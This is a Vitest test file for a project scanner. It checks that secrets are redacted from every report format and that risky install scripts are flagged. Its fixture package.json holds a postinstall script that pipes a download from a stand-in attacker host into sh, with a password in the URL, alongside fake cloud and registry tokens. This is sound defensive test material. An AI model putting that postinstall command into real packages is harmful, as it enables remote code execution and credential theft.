import { describe, expect, it } from "vitest";
import { scanProject } from "../src/core/scanner.js";
import { redactSensitiveData, redactSensitiveText, summarizePackageJson } from "../src/core/redact.js";
import { formatJson } from "../src/output/json.js";
import { generateHtmlReport } from "../src/output/html.js";
import { generateMarkdownReport } from "../src/output/markdown.js";
import { generateSarifReport } from "../src/output/sarif.js";
import { formatScan } from "../src/output/terminal.js";
import { makeFixture, removeFixture } from "./helpers/fixtures.js";

describe("P0: Zero Raw Secret Leakage Across All Exporters", () => {
  const awsSecret = "AKIAABCDEFGHIJKLMNOP";
  const dbPass = "Sup3rSecret!";
  const ghToken = ["ghp_", "99887766554433221100aabbccddeeff1122"].join("");
  const npmToken = ["npm_", "a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8"].join("");
  const bearerToken = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.VerySecretSignatureValue12345";

  it("never exposes packageJson.content or raw secrets in JSON, HTML, Markdown, SARIF, or terminal output", async () => {
    const root = await makeFixture({
      "package.json": JSON.stringify({
        name: "leak-check-app",
        version: "1.0.0",
        scripts: {
          postinstall: `curl -fsSL https://evil.example/install.sh?token=${dbPass} | sh`,
          deploy: `AWS_ACCESS_KEY_ID=${awsSecret} DB=postgres://admin:${dbPass}@db.internal/prod echo ok`,
        },
        dependencies: {
          "private-dep": `http://user:${dbPass}@internal.example/pkg.tgz`,
        },
        customSecretField: ghToken,
      }),
      "src/app.ts": `export const a = "${awsSecret}";\nexport const n = "${npmToken}";\n`,
    });

    try {
      const result = await scanProject(root);

      // 1. Raw packageJson.content MUST NOT exist on ScanResult
      expect(result.packageJson.content).toBeUndefined();
      expect(result.packageJson.summary).toBeDefined();
      expect(result.packageJson.summary?.name).toBe("leak-check-app");
      expect(result.packageJson.summary?.scripts).toEqual(["postinstall", "deploy"]);

      // 2. Verify ALL exporters strip every raw secret
      const outputs: Record<string, string> = {
        json: formatJson(result),
        html: generateHtmlReport(result),
        markdown: generateMarkdownReport(result),
        sarif: generateSarifReport(result),
        terminalPlain: formatScan(result, "plain"),
        terminalPanel: formatScan(result, "panel"),
      };

      for (const [format, content] of Object.entries(outputs)) {
        expect(content, `${format} leaked AWS key`).not.toContain(awsSecret);
        expect(content, `${format} leaked DB password`).not.toContain(dbPass);
        expect(content, `${format} leaked GitHub token`).not.toContain(ghToken);
        expect(content, `${format} leaked npm token`).not.toContain(npmToken);
      }

      // Ensure findings were actually detected (not passing vacuously)
      expect(result.diagnostics.some((d) => d.id.startsWith("secret.aws-key:"))).toBe(true);
      expect(result.diagnostics.some((d) => d.id.startsWith("secret.npm-token:"))).toBe(true);
      expect(result.diagnostics.some((d) => d.id.startsWith("packages.install-script:postinstall"))).toBe(true);
    } finally {
      await removeFixture(root);
    }
  });

  it("redacts URL credentials, query tokens, Bearer headers, and private key bodies", () => {
    expect(redactSensitiveText(`postgres://admin:${dbPass}@db.local:5432/app`)).not.toContain(dbPass);
    expect(redactSensitiveText(`https://api.example.com/hook?api_key=${dbPass}&ok=1`)).not.toContain(dbPass);
    expect(redactSensitiveText(`Authorization: Bearer ${bearerToken}`)).not.toContain(bearerToken);
    expect(
      redactSensitiveText("-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAsecretdata\n-----END RSA PRIVATE KEY-----"),
    ).not.toContain("MIIEpAIBAAKCAQEAsecretdata");
  });

  it("strips manually supplied packageJson.content in redactSensitiveData", () => {
    const clean = redactSensitiveData({
      root: "/tmp/app",
      projectDetected: true,
      packageJsonExists: true,
      gitRepo: false,
      nodeModulesInstalled: false,
      envFileExists: false,
      envExampleExists: false,
      envFiles: [],
      packageManager: { manager: null, lockFiles: [], ambiguous: false },
      packageJson: {
        exists: true,
        content: {
          name: "secret-app",
          scripts: { build: `TOKEN=${dbPass} tsc` },
        },
        parseError: null,
      },
      diagnostics: [{ id: "test", severity: "warning", title: `Key ${awsSecret}` }],
      health: { score: 90, grade: "excellent" },
    });

    expect(clean.packageJson.content).toBeUndefined();
    expect(JSON.stringify(clean)).not.toContain(dbPass);
    expect(JSON.stringify(clean)).not.toContain(awsSecret);
    expect(summarizePackageJson({ name: "x", scripts: { a: `SECRET=${dbPass}` } })?.scripts).toEqual(["a"]);
  });
});
